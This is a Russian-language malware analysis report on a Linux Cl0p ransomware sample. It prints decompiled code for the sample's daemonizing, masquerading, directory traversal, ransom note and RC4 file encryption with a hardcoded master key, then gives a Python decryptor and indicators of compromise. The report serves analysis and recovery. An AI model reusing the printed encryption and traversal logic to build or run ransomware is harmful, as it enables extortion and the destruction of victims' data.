# Отчет - Cl0p Ransomware

В ходе исследования полученного сэмпла и анализа его декомпилированого кода, целевой объект был мной идентифицирован как программа-вымогатель для семейства unix-подобных операционных систем. (При просмотре заголовков в readelf)


Точкой входа в программу является функция main().
Сперва происходит подготовка, в рамках которой вызывается метод `_srandom()`, на вход которому передается метка времени `time(0)`. Таким образом, создается уникальный маркер, который не будут повторяться при каждом новом запуске. Здесь же инициализируется переменная szKeyKey, содержащая уникальный ключ `Jfkdskfku2ir32y7432uroduw8y7318i9018urewfdsZ2Oaifwuieh~~cudsffdsd`, что наводит на мысли о последующем применении шифрования.

```C
int __cdecl __noreturn main(int argc, const char **argv, const char **envp)
{
  int v3; // eax
  char v4; // [esp+8h] [ebp-20h]
  char v5; // [esp+8h] [ebp-20h]
  int v6; // [esp+18h] [ebp-10h]

  v3 = time(0);
  _srandom(v3);

  strcpy(szKeyKey, "Jfkdskfku2ir32y7432uroduw8y7318i9018urewfdsZ2Oaifwuieh~~cudsffdsd");
```

Далее, происходит разделение процессов на родительский и дочерний с использованием метода `_libc_fork()`. Родительская программа завершается, в этот момент происходит передача потока ввода пользователю, а система считает задачу выполненной.
При этом дочерний процесс продолжит свою работу в фоне.

```C
  v6 = _libc_fork();
  if ( v6 > 0 )
    exit(0);
  if ( v6 < 0 )
    exit(1);
```

Следующим шагом выполняется маскировка дочернего процесса, которому присваивается имя `daemon-named`, предположительно, под службу доменных имен для клиентов.
Теперь в syslog журнале можно увидеть строку о том, что успешно был запущен "DNS-сервер"

```C
  _umask(0);
  openlog("daemon-named", 17, 8);
  syslog(5, "Successfully started daemon-name", v4);
```

Далее, процессу присваивается новая независимая сессия, происходит перемещение в новую рабочую директорию `/`  и закрываются потоки ввода/вывода.
После чего запускается бесконечный цикл с вызовом метода `do_heartbeat()`.

```C
  if ( _setsid() < 0 ) exit(1);
  if ( (int)_chdir("/") < 0 ) exit(1);
  _libc_close(0);
  _libc_close(1);
  _libc_close(2);
  while ( 1 )
  {
    do_heartbeat();
    _sleep(-1);
  }
}
```

На первый взгляд кажется, что в теле программы происходит безобидный поиск вложенных файлов в указанных директориях.

```c
int do_heartbeat()
{
  find("/opt", "*.*");
  find("/u01", "*.*");
  find("/u02", "*.*");
  find("/u03", "*.*");
  find("/u04", "*.*");
  find("/home", "*.*");
  find("/root", "*.*");
  return _sleep(-1);
}
```

Однако, если провалиться в метод `find()`, то будет видно, что его функционал будет сильно отличаться от стандартного в языке C.
Отметим, что в перечне директорий для обхода, значатся `/u*`, которые используются в качестве корневых каталогов в Oracle, а так же пользовательские директории `root`, `home` и `opt`. 

```c
int __cdecl find(char *a1, const char *a2)
{
  char filename[1024]; // [esp+38h] [ebp-470h] BYREF
  struct stat buf; // [esp+438h] [ebp-70h] BYREF
  int v6; // [esp+498h] [ebp-10h]
  int v7; // [esp+49Ch] [ebp-Ch]

  v6 = _opendir(a1);
  if ( v6 )
  {
    while ( 1 )
    {
      v7 = _readdir64(v6);
      if ( !v7 )
        break;
      if ( strcmp((const char *)(v7 + 19), ".") && strcmp((const char *)(v7 + 19), "..") )
      {
        CreateRadMe(a1);
        strcpy(filename, a1);
        *(_WORD *)&filename[strlen(filename)] = 47;
        strcat(filename, v7 + 19);
        if ( !std::strstr(filename, "C_I_0P") )
          EncrFile(filename);
        stat64(filename, &buf);
        if ( (buf.st_mode & 0xF000) == 0x4000 ) 
          find(filename, a2);
      }
    }
    _closedir(v6);
    return 0;
  }
  else
  {
    _printf("%s: No such file or directory.\n", a1);
    return 1;
  }
}
```

В каждой обрабатываемой директории малварь вызывает метод `CreateRadMe()`, который оставляет записку от автора с названием `README_C_I_0P.TXT, которая содержит контакт для связи и чат размещенный на onion-ресурсе.

```c
  strcpy(
    addr,
    "CONTACT US BY EMAIL:\n"
    "\runlock@support-mult.com\n"
    "\ror\n"
    "\runlock@rsv-box.com \n"
    "\rOR WRITE TO THE CHAT AT->\n"
    "\rhttp://6v4q5w7di74grj2vtmikzgx2tnq5eagyg2cubpcnqrvvee2ijpmprzqd.onion/remote0/93868e77-1331-411a-9643-dc9ad26a5095"
    "?secret=lasalle \n"
    "\r(use TOR browser) \n"
    "\r");
  _sprintf(filename, "%s/README_C_I_0P.TXT", a1);
```

На основе оригинального пути файла формируется строка с постфиксом `.C_I_0P`. Таким образом, если все файлы в целевых директориях будут содержать данную подстроку в расширении или имени, файлы удастся сохранить в незашифрованном виде.

```C
if ( !std::strstr(filename, "C_I_0P") )
          EncrFile(filename);
        stat64(filename, &buf);
```

Следующим этапом происходит подготовка расширения файлов к шифрованию.

```c
  memset(v5, 0, sizeof(v5));
  strcpy(v5, pathname);
  strcat(v5, ".C_I_0P");
  result = existsFile(v5) ^ 1;
```

Затем происходит изменение прав доступа к файлу на запись/чтение владельца.

```C
  if ( (_BYTE)result )
  {
    _chmod(pathname, 0x180u);
    fd = _libc_open64(pathname, 2, 0x180u, v4);
    if ( fd == -1 )
      return _printf("Error Open %m \n");
    fstat64(fd, &buf);
    len = buf.st_size;
```

В случае, если малварь сталкивается с тяжелыми файлами, с целью оптимизировать скорость обработки файлов, он искусственно ограничивает объем шифрования до первых 100Мб. То есть малварь не шифрует его целеком, а только первую его часть, а остальную игнорирует и переходит к следующему файлу. Так в контексте шифрования базы данных, будет зашифрована только первая часть файла, которая содержит заголовки и индексы таблиц.

```C
    st_blksize = buf.st_blksize;
    if ( *(_QWORD *)&buf.st_size > 0x5F5E100u )
    {
      len = 100000000;
      st_blksize = 0;
    }
```

Указатель `addr` используется для прямого изменения содержимого на диске.

```c
addr = (void *)_mmap64(nullptr, len, 3, 1, fd, 0, 0);
_libc_close(fd);
```

В `v6` создается массив случайных чисел длиной 117 байт. `pocT` - это судя по всему какая то переменная, содержащая алфавит(таблицу символов), символы которого выбираются псевдослучайным образом по `randx()`. 

```C
      for ( i = 0; i <= 116; ++i )
      {
        v2 = i;
        v6[v2] = pocT[randx()];
      }
```

В память `addr` помещен файл, который отправляется на шифрование алгоритмом RC4, сгенерированным в предыдущем блоке кода, 117-символьным ключом.

```C
_rc4Full(v6, 0x75u, addr, len);
```

Возникает резонный вопрос, "Как малварь использует ключ `Jfkdskfku2ir32y7432uroduw8y7318i9018urewfdsZ2Oaifwuieh~~cudsffdsd` жестко вшитый в переменной `szKeyKey`?". 

```C
      v3 = strlen(szKeyKey) + 1;
      v12 = v3 - 1;
      _rc4Full(szKeyKey, v3 - 1, v6, 0x75u);
      Createkey(pathname, v6);
```

После того, как малварь шифрует файл случайно сгенерированным ключом `v6`, он повторно вызывает метод `_rc4Full()`, и на этот раз шифруется сам сессионный ключ в `v6` ключом `szKeyKey`, после чего используя в методе `Createkey()`, сохраняя его в первые 256 байт буфера `addr` зашифрованного файла.

```c
int __cdecl Createkey(char *a1, unsigned __int8 *addr)
{
  char v3; // [esp+Ch] [ebp-11Ch]
  char filename[256]; // [esp+24h] [ebp-104h] BYREF
  int fd; // [esp+124h] [ebp-4h]

  _sprintf((int)filename, "%s.C_I_0P", a1);
  fd = _libc_open64(filename, 66, 0x1B4u, v3);
  _libc_write(fd, addr, 0x100u);
  return _libc_close(fd);
}
```

Если внимательно посмотреть на криптографическую схему, можно заметить, что алгоритм RC4 является симметричным. Соответственно, зная местер-ключ (`szKeyKey`) и зашифрованные им ключи, которые хранятся в соответствующих файлах `.C_I_0P`, мы можем обратить операцию шифрования в обратную сторону.

## Пишем декриптор

После проведения анализа сэмпла в IDA, было интересно понаблюдать работой малваря на практике. Запустив объект, он ожидаемо выполнил заложенный в него функционал и перешел в спящий режим.

Далее я потушил виртуальную машину, на которой наблюдал за малварей, и примонтировав файловую ее систему, перенес несколько объектов, зашифрованных объектов дальнейшего исследования.

![[Pasted image 20261022233103.png]]

Так например один из файлов пережил шифрование и остался не тронутым малварем, поскольку в его имени содержится подстрока `C_I_0P`.

Остальные объекты остались зашифрованными
![[Pasted image 20261022233316.png]]

Результат работы декриптора
![[Pasted image 20261022233545.png]]

```python

import os
import sys


def rc4_crypt(key: bytes, data: bytearray):
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
        
    i_idx = 0
    j_idx = 0
    for k in range(len(data)):
        i_idx = (i_idx + 1) % 256
        j_idx = (j_idx + S[i_idx]) % 256
        S[i_idx], S[j_idx] = S[j_idx], S[i_idx]
        data[k] ^= S[(S[i_idx] + S[j_idx]) % 256]


def get_file_key(file):
    key_file_path = file + ".C_I_0P"
    print(f"file key name: {key_file_path}")

    with open(key_file_path,'rb') as f_k:
        encrypt = bytearray(f_k.read(117))
    return encrypt


def decryptor(file:str):
    szKeyKey = b'Jfkdskfku2ir32y7432uroduw8y7318i9018urewfdsZ2Oaifwuieh~~cudsffdsd'
    f_key = get_file_key(file)
    print(f_key)

    try:
        rc4_crypt(szKeyKey, f_key)
        session_key = bytes(f_key)
        decrypt_rc4(file, session_key)
        return True
    
    except Exception as e:
        print(f"Error {e}")
        return False


def decrypt_rc4(file_path:str, key:bytes):
    with open(file_path, 'rb') as f:
        file_size = os.path.getsize(file_path)
        flen = min(file_size,100_000_000)
        data = bytearray(f.read(flen))
        rc4_crypt(key, data)
        f.seek(0)
        f.write(data)

if __name__ == '__main__':
    a = sys.argv[1]
    print(decryptor(sys.argv[1]))
```
## IOC

### Hash

MD5
31e0439e6ef1dd29c0db6d96bac59446
SHA-1
46b02cc186b85e11c3d59790c3a0bfd2ae1f82a5
SHA-256
09d6dab9b70a74f61c41eaa485b37de9a40c86b6d2eae7413db11b4e6a8256ef

## Domain

`support-mult[.]com`
`rsv-box[.]com`
`6v4q5w7di74grj2vtmikzgx2tnq5eagyg2cubpcnqrvvee2ijpmprzqd[.]onion`

## Email

`runlock[@]support-mult[.]com`
`runlock[@]rsv-box[.]com`

## URL

`hxxp[:]//6v4q5w7di74grj2vtmikzgx2tnq5eagyg2cubpcnqrvvee2ijpmprzqd[.]onion/remote0/93868e77-1331-411a-9643-dc9ad26a5095?secret=lasalle`

## Files

`README_C_I_0P.TXT`
`*C_I_0P*`


